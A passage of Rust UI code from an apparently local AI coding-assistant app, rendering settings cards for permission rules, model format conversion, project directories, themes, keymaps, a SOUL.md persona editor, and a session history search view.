        .w_full()
        .padding(14.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel)
        .border(t.hairline_width, t.accent.alpha(0.42))
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .child(micro_badge(t, "50X SAFETY ENGINE", Tone::Accent))
                        .child(
                            text("Permission & Safety Rules Manager")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        ),
                )
                .child(pill_button(
                    t,
                    format!("{key_prefix}-rules-reset"),
                    "Reset all rules",
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.reset_permission_rules(),
                )),
        )
        .child(watchdog_strip)
        .child(
            col()
                .w_full()
                .gap(6.0)
                .child(
                    text(format!(
                        "Persistent rules (`~/.sonic/permissions.toml`) · {} active",
                        s.permission_rules.len()
                    ))
                    .font(t.text_xs_bold())
                    .color(t.text_muted),
                )
                .child(rules_box)
                .child(add_rule_bar),
        )
        .child(tester_col)
}

/// `.sonic` Native Format Converter card inside `Settings -> Models & Speed`.
fn render_sonic_format_converter_card(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let profile = s.selected_convert_profile();
    let sample_in = if !s.convert_gguf_input.text.trim().is_empty() {
        s.convert_gguf_input.text.trim().to_owned()
    } else if let Some(m) = s.active_model_entry() {
        m.path.clone()
    } else {
        "model.gguf".to_owned()
    };
    let sample_out = std::path::Path::new(&sample_in)
        .with_extension("sonic")
        .display()
        .to_string();
    let cli_hint = format!("sonic convert \"{sample_in}\" \"{sample_out}\" --profile {profile}");
    let cli_copy = cli_hint.clone();

    let profiles = [
        (0usize, "Lossless", "Zero quality loss SuperTileQ4K/Q6K"),
        (1usize, "Balanced", "3.50 bpw middle FFN + Q4_G32 LM Head"),
        (2usize, "Turbo", "Max RTX 4060 M=1 tok/s (~1.85 GB active)"),
    ];
    let mut prof_row = row().gap(5.0).flex_wrap().center_y();
    for (idx, lbl, _desc) in profiles {
        prof_row = prof_row.child(pill_button(
            t,
            format!("cfg-sonic-prof-{idx}"),
            lbl,
            s.convert_profile_idx == idx,
            false,
            move |app: &mut SonicLinuxApp| app.convert_profile_idx = idx,
        ));
    }

    let mut card = col()
        .key("settings-sonic-converter-card")
        .w_full()
        .padding(14.0)
        .gap(10.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.card)
        .border(t.hairline_width, t.info.alpha(0.42))
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(7.0)
                        .center_y()
                        .child(svg_icon(&icons::SONIC_MARK_ICON, 14.5, t.info))
                        .child(
                            text(".sonic Native CUDA Format Converter (SNCM v1)")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(micro_badge(t, "Zero-Copy <500ms load", Tone::Info)),
                )
                .child(prof_row),
        )
        .child(
            text("Pre-packs GGUF weights into 4 KiB page-aligned sm_89 warp bitplanes (SuperTileQ4K / SONIC_Q3_G64 / SONIC_Q4_G32) with embedded tokenizer — eliminating load-time repacking.")
                .font(t.text_xs())
                .color(t.text_muted)
                .wrap(),
        )
        .child(
            row()
                .w_full()
                .gap(8.0)
                .center_y()
                .child(
                    row()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(9.0)
                        .py(6.0)
                        .radius(7.0)
                        .fill(t.composer_bg)
                        .border(t.hairline_width, t.border_strong)
                        .child(
                            text_input(&s.convert_gguf_input, t.mono_xs())
                                .key("cfg-sonic-convert-input")
                                .label("Local GGUF model path to convert")
                                .w_full()
                                .fill(Color::TRANSPARENT)
                                .color(t.text)
                                .placeholder(
                                    "Leave blank to convert active model, or paste path to .gguf...",
                                    t.text_faint,
                                )
                                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                                    &mut app.convert_gguf_input
                                })),
                        ),
                )
                .child(pill_button(
                    t,
                    "cfg-sonic-convert-run",
                    if s.convert_running {
                        "Converting..."
                    } else {
                        "Convert to .sonic"
                    },
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.trigger_convert_gguf_to_sonic(),
                )),
        )
        .child(
            row()
                .w_full()
                .px(9.0)
                .py(6.0)
                .gap(8.0)
                .radius(7.0)
                .fill(t.code_bg)
                .border(t.hairline_width, t.border_subtle)
                .justify_between()
                .center_y()
                .child(
                    text(cli_hint)
                        .font(t.mono_xs())
                        .color(t.text_muted)
                        .grow(1.0)
                        .min_w(0.0)
                        .truncate(),
                )
                .child(
                    row()
                        .key("cfg-sonic-convert-copy")
                        .role("button")
                        .label("Copy sonic convert command")
                        .focusable(true)
                        .cursor(Cursor::Pointer)
                        .px(7.0)
                        .py(3.0)
                        .radius(5.0)
                        .hover(t.hover)
                        .on_press(move |app: &mut SonicLinuxApp, tx: &mut Tx| {
                            tx.copy(cli_copy.clone());
                            app.last_notice = Some("Copied `sonic convert` CLI command.".to_owned());
                        })
                        .child(text("Copy CLI").font(t.mono_xs_bold()).color(t.accent)),
                ),
        );

    if let Some(ref st) = s.convert_status {
        card = card.child(
            text(st.clone())
                .key("cfg-sonic-convert-status")
                .font(t.mono_xs())
                .color(t.accent)
                .wrap(),
        );
    }

    card
}

fn render_settings_projects(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let add_bar = row()
        .w_full()
        .px(12.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .child(svg_icon(&icons::FOLDER_ADD_LEFT, 15.0, t.accent))
        .child(
            text_input(&s.project_dir_input, t.mono_sm())
                .key("cfg-project-dir-input")
                .label("Add project directory path")
                .grow(1.0)
                .fill(Color::TRANSPARENT)
                .color(t.text)
                .placeholder(
                    "Enter local directory path (e.g. ~/Projects/my-app)...",
                    t.text_faint,
                )
                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                    &mut app.project_dir_input
                }))
                .on_submit(|app: &mut SonicLinuxApp, _tx| app.add_project_from_input()),
        )
        .child(
            row()
                .key("cfg-project-browse-btn")
                .role("button")
                .label("Browse project folder")
                .focusable(true)
                .cursor(Cursor::Pointer)
                .px(9.0)
                .py(5.0)
                .gap(5.0)
                .radius(7.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_strong)
                .hover(t.hover)
                .center_y()
                .on_press(|_app: &mut SonicLinuxApp, tx: &mut Tx| {
                    let opts = FileDialogOptions {
                        title: "Choose Project Directory".into(),
                        ..Default::default()
                    };
                    tx.open_folder(opts, |app: &mut SonicLinuxApp, res, _| match res {
                        Ok(Some(path)) => {
                            app.project_dir_input.text = path.display().to_string();
                            app.add_project_from_input();
                        }
                        Ok(None) => {}
                        Err(err) => {
                            app.last_notice = Some(format!("Folder picker error: {err}"));
                        }
                    });
                })
                .child(svg_icon(&icons::FOLDER, 12.5, t.accent))
                .child(
                    text("Browse folder...")
                        .font(t.text_xs_bold())
                        .color(t.text)
                        .nowrap(),
                ),
        )
        .child(pill_button(
            t,
            "cfg-project-add-btn",
            "Add directory",
            false,
            true,
            |app: &mut SonicLinuxApp| app.add_project_from_input(),
        ));

    let mut proj_list = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    for (idx, proj) in s.config.projects.iter().enumerate() {
        let is_last = idx + 1 == s.config.projects.len();
        let is_active = s.workspace_root.display().to_string() == proj.path;
        let ro_text = if proj.read_only_paths.is_empty() {
            "No read-only subpaths".to_owned()
        } else {
            format!("Read-only: {}", proj.read_only_paths.join(", "))
        };

        proj_list = proj_list.child(
            row()
                .key(format!("cfg-proj-row-{}", proj.name))
                .w_full()
                .border_sides(
                    [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                    t.border_subtle,
                )
                .child(el().w(2.5).h_full().fill(if is_active {
                    t.accent
                } else {
                    Color::TRANSPARENT
                }))
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(14.0)
                        .py(12.0)
                        .gap(8.0)
                        .child(
                            row()
                                .w_full()
                                .justify_between()
                                .center_y()
                                .gap(10.0)
                                .child(
                                    row()
                                        .gap(8.0)
                                        .center_y()
                                        .grow(1.0)
                                        .min_w(0.0)
                                        .child(project_badge(t, &proj.name))
                                        .child(
                                            col()
                                                .grow(1.0)
                                                .min_w(0.0)
                                                .gap(1.0)
                                                .child(
                                                    row()
                                                        .gap(6.0)
                                                        .center_y()
                                                        .child(
                                                            text(proj.name.clone())
                                                                .font(t.text_sm_bold())
                                                                .color(t.text),
                                                        )
                                                        .child(if is_active {
                                                            micro_badge(
                                                                t,
                                                                "Active root",
                                                                Tone::Accent,
                                                            )
                                                        } else {
                                                            el()
                                                        }),
                                                )
                                                .child(
                                                    text(proj.path.clone())
                                                        .font(t.mono_xs())
                                                        .color(t.text_faint)
                                                        .truncate(),
                                                ),
                                        ),
                                )
                                .child(
                                    row()
                                        .gap(6.0)
                                        .center_y()
                                        .child(pill_button(
                                            t,
                                            format!("cfg-proj-sb-{idx}"),
                                            format!("Sandbox: {}", proj.sandbox_override.label()),
                                            false,
                                            false,
                                            move |app: &mut SonicLinuxApp| {
                                                if let Some(p) = app.config.projects.get_mut(idx) {
                                                    p.sandbox_override = p.sandbox_override.next();
                                                }
                                            },
                                        ))
                                        .child(pill_button(
                                            t,
                                            format!("cfg-proj-wt-{idx}"),
                                            if proj.worktree_isolation {
                                                "Worktree: On"
                                            } else {
                                                "Direct"
                                            },
                                            proj.worktree_isolation,
                                            false,
                                            move |app: &mut SonicLinuxApp| {
                                                if let Some(p) = app.config.projects.get_mut(idx) {
                                                    p.worktree_isolation = !p.worktree_isolation;
                                                }
                                            },
                                        ))
                                        .child(pill_button(
                                            t,
                                            format!("cfg-proj-use-{idx}"),
                                            if is_active { "Selected" } else { "Activate" },
                                            is_active,
                                            false,
                                            move |app: &mut SonicLinuxApp| {
                                                app.select_project_workspace(idx);
                                            },
                                        )),
                                ),
                        )
                        .child(
                            row().w_full().justify_between().center_y().child(
                                text(format!("Branch: {}  ·  {ro_text}", proj.default_branch))
                                    .font(t.mono_xs())
                                    .color(t.text_faint),
                            ),
                        ),
                ),
        );
    }

    col()
        .key("settings-panel-projects")
        .w_full()
        .gap(16.0)
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Register local directory")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(add_bar),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text(format!(
                        "Managed project directories ({})",
                        s.config.projects.len()
                    ))
                    .font(t.text_sm_bold())
                    .color(t.text),
                )
                .child(proj_list),
        )
}

fn render_settings_appearance(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let mut theme_grid = col().key("settings-theme-grid").w_full().gap(10.0);
    for (row_idx, chunk) in ThemeMode::ALL.chunks(4).enumerate() {
        let mut theme_row = row()
            .key(format!("settings-theme-row-{row_idx}"))
            .w_full()
            .gap(10.0);
        for &mode in chunk {
            let preview = SonicTokens::for_mode(mode);
            let active = s.theme_mode == mode;
            theme_row = theme_row.child(
                col()
                    .key(format!("settings-theme-{}", mode.id()))
                    .role("button")
                    .label(mode.label())
                    .focusable(true)
                    .cursor(Cursor::Pointer)
                    .grow(1.0)
                    .min_w(0.0)
                    .padding(11.0)
                    .gap(7.0)
                    .radius(10.0)
                    .continuous_corners()
                    .fill(if active {
                        t.surface_active
                    } else {
                        t.panel_subtle
                    })
                    .border(
                        if active { 1.5 } else { t.hairline_width },
                        if active { t.accent } else { t.border_subtle },
                    )
                    .hover(t.hover)
                    .on_press(move |app: &mut SonicLinuxApp| app.set_theme(mode))
                    .child(
                        row()
                            .w_full()
                            .h(34.0)
                            .padding(4.5)
                            .gap(4.5)
                            .radius(7.0)
                            .fill(preview.frame)
                            .border(1.0, preview.border_subtle)
                            .child(el().w(20.0).h_full().radius(4.0).fill(preview.sidebar))
                            .child(
                                col()
                                    .grow(1.0)
                                    .h_full()
                                    .padding(4.5)
                                    .gap(3.5)
                                    .radius(4.0)
                                    .fill(preview.panel)
                                    .child(el().w(38.0).h(4.5).radius(2.0).fill(preview.text))
                                    .child(el().w(24.0).h(3.5).radius(2.0).fill(preview.accent)),
                            ),
                    )
                    .child(
                        row()
                            .w_full()
                            .justify_between()
                            .center_y()
                            .gap(4.0)
                            .child(
                                text(mode.label())
                                    .font(t.text_xs_bold())
                                    .color(t.text)
                                    .truncate(),
                            )
                            .child(if active {
                                svg_icon(&icons::CIRCLE_CHECK, 13.0, t.accent)
                            } else {
                                el().key(format!("theme-check-empty-{}", mode.id()))
                            }),
                    )
                    .child(
                        text(mode.description())
                            .font(t.text_2xs())
                            .color(t.text_muted)
                            .wrap(),
                    ),
            );
        }
        theme_grid = theme_grid.child(theme_row);
    }

    let mut scale_row = row().gap(5.0).center_y();
    for (pct, lbl) in [
        (100u16, "100%"),
        (110u16, "110% (2K)"),
        (120u16, "120%"),
        (130u16, "130%"),
    ] {
        scale_row = scale_row.child(pill_button(
            t,
            format!("cfg-scale-{pct}"),
            lbl,
            s.config.font_scale_pct == pct,
            false,
            move |app: &mut SonicLinuxApp| app.set_font_scale_pct(pct),
        ));
    }

    let locale_row = row()
        .gap(8.0)
        .center_y()
        .child(icon_pill_button(
            t,
            "settings-locale-en",
            "English (LTR)",
            &icons::GLOBE,
            s.locale == Locale::En,
            false,
            |app: &mut SonicLinuxApp| app.locale = Locale::En,
        ))
        .child(icon_pill_button(
            t,
            "settings-locale-ar",
            "العربية (RTL)",
            &icons::GLOBE,
            s.locale == Locale::Ar,
            false,
            |app: &mut SonicLinuxApp| app.locale = Locale::Ar,
        ));

    let workflow_card = col()
        .key("settings-appearance-workflow")
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Auto-format on edit",
            "Format modified files automatically with rustfmt, biome/prettier, ruff, gofmt, or clang-format",
            toggle_pill(
                t,
                "cfg-app-auto-format",
                s.config.auto_format_on_edit,
                |app: &mut SonicLinuxApp| {
                    app.config.auto_format_on_edit = !app.config.auto_format_on_edit;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Completion sound chime",
            "Play a subtle local audio chime when a long turn completes or requests user input",
            toggle_pill(
                t,
                "cfg-app-completion-sound",
                s.config.completion_sound,
                |app: &mut SonicLinuxApp| {
                    app.config.completion_sound = !app.config.completion_sound;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Desktop attention alerts",
            "Surface local attention indicators when an approval or question is waiting",
            toggle_pill(
                t,
                "cfg-app-desktop-notifs",
                s.config.desktop_notifications,
                |app: &mut SonicLinuxApp| {
                    app.config.desktop_notifications = !app.config.desktop_notifications;
                },
            ),
            true,
        ));

    let mut shortcut_list = col()
        .key("settings-keymap-list")
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);
    for (idx, entry) in s.config.keymap.iter().enumerate() {
        let is_last = idx + 1 == s.config.keymap.len();
        shortcut_list = shortcut_list.child(
            row()
                .key(format!("keymap-row-{}", entry.action))
                .w_full()
                .px(14.0)
                .py(8.5)
                .justify_between()
                .center_y()
                .gap(10.0)
                .border_sides(
                    [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                    t.border_subtle,
                )
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .grow(1.0)
                        .min_w(0.0)
                        .child(
                            text(entry.label.clone())
                                .font(t.text_xs_bold())
                                .color(t.text)
                                .truncate(),
                        )
                        .child(
                            text(entry.action.clone())
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .nowrap(),
                        ),
                )
                .child(keycap(t, &entry.binding)),
        );
    }

    col()
        .key("settings-panel-appearance")
        .w_full()
        .gap(16.0)
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .child(
                            text("Theme (8 curated palettes)")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(micro_badge(t, s.theme_mode.label(), Tone::Accent)),
                )
                .child(theme_grid),
        )
        .child(
            col()
                .w_full()
                .radius(10.0)
                .continuous_corners()
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_subtle)
                .child(setting_row(
                    t,
                    "UI font scale",
                    "Adjust Inter & IBM Plex Mono density across all panes",
                    scale_row,
                    false,
                ))
                .child(setting_row(
                    t,
                    "Language & layout direction",
                    "Switch between English (LTR) and Arabic (RTL) mirrored chrome",
                    locale_row,
                    true,
                )),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Workflow & feedback")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(workflow_card),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .child(
                            text(format!("Keymap ({} shortcuts)", s.config.keymap.len()))
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(pill_button(
                            t,
                            "cfg-keymap-reset",
                            "Reset defaults",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| {
                                app.config.keymap =
                                    crate::opencode_parity::default_keymap_entries();
                                app.last_notice =
                                    Some("Restored default desktop keymap.".to_owned());
                            },
                        )),
                )
                .child(shortcut_list),
        )
}

/// First-class Hermes-style `SOUL.md` Editor (Global `~/.sonic/SOUL.md` + Project `.sonic/SOUL.md`).
#[must_use]
pub fn render_soul_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let active_path = s.soul.path_for_scope(s.soul_scope).to_path_buf();
    let open_path = active_path.clone();
    let save_label = match &s.soul.last_saved_at {
        Some(ts) => format!("Saved ({ts})"),
        None => "Save SOUL.md".to_owned(),
    };
    let has_project_overlay = s
        .soul
        .project_content
        .as_deref()
        .is_some_and(|c| !c.trim().is_empty());
    let est_tokens = s.soul.estimated_tokens();

    let header = view_header(
        t,
        "SOUL.md — Persona & Preferences",
        "Injected cleanly in plain model-agnostic prose at the top of every session's system prompt (Gemma 4, Qwen, Llama, DeepSeek)",
        Some(
            row()
                .shrink_by(0.0)
                .gap(6.0)
                .center_y()
                .child(icon_pill_button(
                    t,
                    "soul-reload-btn",
                    "Reload",
                    &icons::REFRESH,
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.reload_soul_from_disk(),
                ))
                .child(icon_pill_button(
                    t,
                    "soul-reset-btn",
                    "Reset",
                    &icons::RESET,
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.reset_soul_to_starter(),
                ))
                .child(
                    row()
                        .key("soul-open-os-btn")
                        .role("button")
                        .label("Open SOUL.md in OS editor")
                        .focusable(true)
                        .cursor(Cursor::Pointer)
                        .px(9.0)
                        .py(5.5)
                        .gap(5.0)
                        .radius(7.0)
                        .continuous_corners()
                        .fill(t.panel_subtle)
                        .border(t.hairline_width, t.border_strong)
                        .hover(t.hover)
                        .center_y()
                        .on_press(move |_app: &mut SonicLinuxApp, tx: &mut Tx| {
                            let _ = tx.open_path(&open_path);
                        })
                        .child(svg_icon(&icons::FOLDER, 13.0, t.text_muted))
                        .child(
                            text("Open file")
                                .font(t.text_xs_bold())
                                .color(t.text)
                                .nowrap(),
                        ),
                )
                .child(icon_pill_button(
                    t,
                    "soul-save-btn",
                    save_label,
                    &icons::CHECK,
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.save_soul_from_editor(),
                )),
        ),
    );

    let scope_bar = row()
        .w_full()
        .justify_between()
        .center_y()
        .gap(10.0)
        .child(
            row()
                .gap(6.0)
                .center_y()
                .child(pill_button(
                    t,
                    "soul-scope-global",
                    SoulScope::Global.label(),
                    s.soul_scope == SoulScope::Global,
                    false,
                    |app: &mut SonicLinuxApp| app.set_soul_scope(SoulScope::Global),
                ))
                .child(pill_button(
                    t,
                    "soul-scope-project",
                    SoulScope::Project.label(),
                    s.soul_scope == SoulScope::Project,
                    false,
                    |app: &mut SonicLinuxApp| app.set_soul_scope(SoulScope::Project),
                )),
        )
        .child(
            row()
                .gap(8.0)
                .center_y()
                .child(micro_badge(
                    t,
                    format!("~{est_tokens} tok injected"),
                    Tone::Accent,
                ))
                .child(micro_badge(
                    t,
                    if has_project_overlay {
                        "Project overlay active"
                    } else {
                        "Global only"
                    },
                    if has_project_overlay {
                        Tone::Success
                    } else {
                        Tone::Neutral
                    },
                )),
        );

    let editor_box = col()
        .key("soul-editor-card")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(380.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.code_bg)
        .border(t.hairline_width, t.border_strong)
        .child(
            row()
                .w_full()
                .px(12.0)
                .py(8.0)
                .justify_between()
                .center_y()
                .border_sides([0.0, 0.0, t.hairline_width, 0.0], t.border_subtle)
                .child(
                    row()
                        .gap(6.0)
                        .center_y()
                        .child(svg_icon(&icons::BRAIN, 13.5, t.accent))
                        .child(
                            text(active_path.display().to_string())
                                .font(t.mono_xs_bold())
                                .color(t.text)
                                .truncate(),
                        ),
                )
                .child(
                    text(format!("{} chars", s.soul_editor.text.len()))
                        .font(t.mono_xs())
                        .color(t.text_faint)
                        .nowrap(),
                ),
        )
        .child(
            col()
                .w_full()
                .grow(1.0)
                .min_h(0.0)
                .padding(14.0)
                .scroll(ScrollSpec::default())
                .child(
                    text_input(&s.soul_editor, t.mono_sm())
                        .key("soul-editor-input")
                        .label("SOUL.md multi-line editor")
                        .w_full()
                        .min_h(340.0)
                        .fill(Color::TRANSPARENT)
                        .color(t.text)
                        .placeholder(
                            "Describe your identity, coding preferences, communication style, and rules...",
                            t.text_faint,
                        )
                        .on_edit(edit_access(|app: &mut SonicLinuxApp| &mut app.soul_editor)),
                ),
        );

    let sidebar_info = col()
        .key("soul-sidebar-info")
        .w(320.0)
        .h_full()
        .min_h(0.0)
        .gap(12.0)
        .scroll(ScrollSpec::default())
        .child(render_auto_tune_card(s, t, "soul-autotune"))
        .child(render_hermes_memory_quick_inspect_card(t))
        .child(
            surface_card(t)
                .key("soul-how-it-works")
                .child(
                    text("How SOUL.md works")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(
                    text("Every new and active session prepends your global ~/.sonic/SOUL.md plus any project-local .sonic/SOUL.md overlay in plain, model-agnostic prose.")
                        .font(t.text_xs())
                        .color(t.text_muted)
                        .wrap(),
                )
                .child(kv_pair(
                    t,
                    "Global file",
                    "~/.sonic/SOUL.md",
                    Tone::Accent,
                ))
                .child(kv_pair(
                    t,
                    "Project overlay",
                    if has_project_overlay {
                        ".sonic/SOUL.md (active)"
                    } else {
                        ".sonic/SOUL.md (optional)"
                    },
                    if has_project_overlay {
                        Tone::Success
                    } else {
                        Tone::Neutral
                    },
                ))
                .child(kv_pair(
                    t,
                    "Last saved",
                    s.soul.last_saved_at.as_deref().unwrap_or("not modified yet"),
                    Tone::Info,
                )),
        )
        .child(
            surface_card(t)
                .key("soul-model-tools")
                .child(
                    text("Model-accessible tools")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(
                    text("Any local model can inspect or evolve your persona with full SHA-256 audit logging:")
                        .font(t.text_xs())
                        .color(t.text_muted)
                        .wrap(),
                )
                .child(kv_pair(t, "read_soul", "Read global/project SOUL.md", Tone::Accent))
                .child(kv_pair(
                    t,
                    "update_soul",
                    "Append/replace + auto-reload UI",
                    Tone::Success,
                ))
                .child(kv_pair(t, "Slash command", "/soul", Tone::Neutral)),
        );

    let mut root = col()
        .key("view-soul")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(14.0)
        .child(header)
        .child(scope_bar);

    if let Some(ref notice) = s.last_notice {
        root = root.child(
            row()
                .key("soul-notice-banner")
                .w_full()
                .px(12.0)
                .py(7.0)
                .radius(8.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.accent.alpha(0.35))
                .justify_between()
                .center_y()
                .child(text(notice.clone()).font(t.text_xs()).color(t.text))
                .child(pill_button(
                    t,
                    "soul-dismiss-notice",
                    "Dismiss",
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.last_notice = None,
                )),
        );
    }

    root.child(
        row()
            .w_full()
            .grow(1.0)
            .min_h(0.0)
            .gap(16.0)
            .child(editor_box)
            .child(sidebar_info),
    )
}

/// Searchable Session History & Cross-Session Inspector view.
#[must_use]
pub fn render_history_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let query = s.history_search_input.text.trim().to_ascii_lowercase();
    let matching: Vec<&crate::inbox::InboxThread> = s
        .inbox
        .threads
        .iter()
        .filter(|thr| {
            if query.is_empty() {
                return true;
            }
            let hdr = format!(
                "{} {} {} {} {}",
                thr.id, thr.title, thr.project, thr.branch, thr.model
            )
            .to_ascii_lowercase();
            hdr.contains(&query)
                || thr
                    .timeline
                    .iter()
                    .any(|e| e.body.to_ascii_lowercase().contains(&query))
        })
        .collect();

    let preview_id = s
        .inspector_session_id
        .as_deref()
        .filter(|id| matching.iter().any(|thr| thr.id == *id))
        .or_else(|| {
            matching
                .iter()
                .find(|thr| thr.id != s.inbox.selected_id)
                .map(|thr| thr.id.as_str())
        })
        .or_else(|| matching.first().map(|thr| thr.id.as_str()))
        .unwrap_or("");

    let header = view_header(
        t,
        "Session History & Cross-Session Inspector",
        "Every session keeps an isolated KV slot & context window. Search history, preview other sessions, and attach them via @session:<id>.",
        Some(
            row()
                .gap(8.0)
                .center_y()
                .child(micro_badge(
                    t,
                    format!("{} sessions stored", s.inbox.threads.len()),
                    Tone::Accent,
                ))
                .child(pill_button(
                    t,
                    "history-new-session",
                    "New session",
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.new_session(),
                )),
        ),
    );

    let search_bar = row()
        .w_full()
        .px(12.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .child(svg_icon(&icons::MAGNIFYING_GLASS, 14.0, t.text_muted))
        .child(
            text_input(&s.history_search_input, t.text_sm())
                .key("history-search-input")
                .label("Search across all session history")
                .grow(1.0)
                .fill(Color::TRANSPARENT)
                .color(t.text)
                .placeholder(
                    "Search titles, messages, tool logs, branches, or session IDs...",
                    t.text_faint,
                )
                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                    &mut app.history_search_input
                })),
        )
        .child(
            text(format!("{} match(es)", matching.len()))
                .font(t.mono_xs())
                .color(t.text_faint)
                .nowrap(),
        );

    let mut list_col = col().w_full().gap(6.0);
    for thr in &matching {
        let tid = thr.id.clone();
        let selected = thr.id == preview_id;
        let is_current = thr.id == s.inbox.selected_id;
        list_col = list_col.child(
            col()
                .key(format!("hist-row-{tid}"))
                .role("button")
                .label(thr.title.clone())
                .focusable(true)
                .cursor(Cursor::Pointer)
                .w_full()
                .padding(11.0)
                .gap(5.0)
                .radius(10.0)
                .continuous_corners()
                .fill(if selected {
                    t.surface_active
                } else {
                    t.panel_subtle
                })
                .border(
                    t.hairline_width,
                    if selected {
                        t.accent.alpha(0.55)
                    } else {
                        t.border_subtle
                    },
                )
                .hover(t.hover)
                .on_press(move |app: &mut SonicLinuxApp| {
                    app.inspector_session_id = Some(tid.clone());
                })
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .gap(6.0)
                        .child(
                            text(thr.title.clone())
                                .font(t.text_sm_bold())
                                .color(t.text)
                                .grow(1.0)
                                .min_w(0.0)
                                .truncate(),
                        )
                        .child(micro_badge(
                            t,
                            if is_current {
                                "current"
                            } else {
                                thr.status.label()
                            },
                            if is_current {
                                Tone::Accent
                            } else {
                                thr.status.tone()
                            },
                        )),
                )
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .gap(6.0)
                        .child(
                            text(format!(
                                "@session:{} · {} · {}",
                                thr.id, thr.project, thr.branch
                            ))
                            .font(t.mono_xs())
                            .color(t.text_faint)
                            .truncate(),
                        )
                        .child(
                            text(format!(
                                "{}k ctx · {} turns",
                                thr.context_window_k,
                                thr.timeline.len()
                            ))
                            .font(t.mono_xs())
                            .color(t.text_muted)
                            .nowrap(),
                        ),
                ),
        );
    }

    let detail_pane = if let Some(thr) = matching.iter().find(|x| x.id == preview_id) {
        let ref_id = thr.id.clone();
        let open_id = thr.id.clone();
        let is_current = thr.id == s.inbox.selected_id;

        let mut turns = col().w_full().gap(8.0);
        if thr.timeline.is_empty() {
            turns = turns.child(
                text("No messages in this session yet.")
                    .font(t.text_xs())
                    .color(t.text_faint),
            );
        } else {
            for entry in &thr.timeline {
                let role_label = match &entry.kind {
                    TimelineEntryKind::UserPrompt => "User".to_owned(),
                    TimelineEntryKind::AssistantReply { .. } => "Assistant".to_owned(),
                    TimelineEntryKind::ToolCall {
                        tool_name, target, ..
                    } => format!("Tool · {tool_name} ({target})"),
                    TimelineEntryKind::SkillActivated { skill_id, .. } => {
                        format!("Skill · /{skill_id}")
                    }
                    TimelineEntryKind::DiffSummary {
                        files_changed,
                        insertions,
                        deletions,
                    } => format!("Diff · {files_changed} files (+{insertions}/-{deletions})"),
                    _ => "Event".to_owned(),
                };
                turns = turns.child(
                    col()
                        .key(format!("hist-turn-{}", entry.id))
                        .w_full()
                        .padding(10.0)
                        .gap(4.0)
                        .radius(8.0)
                        .fill(t.code_bg)
                        .border(t.hairline_width, t.border_subtle)
                        .child(
                            row()
                                .w_full()
                                .justify_between()
                                .center_y()
                                .child(text(role_label).font(t.mono_xs_bold()).color(t.accent))
                                .child(
                                    text(entry.timestamp.clone())
                                        .font(t.mono_xs())
                                        .color(t.text_faint),
                                ),
                        )
                        .child(
                            text(entry.body.clone())
                                .font(t.text_xs())
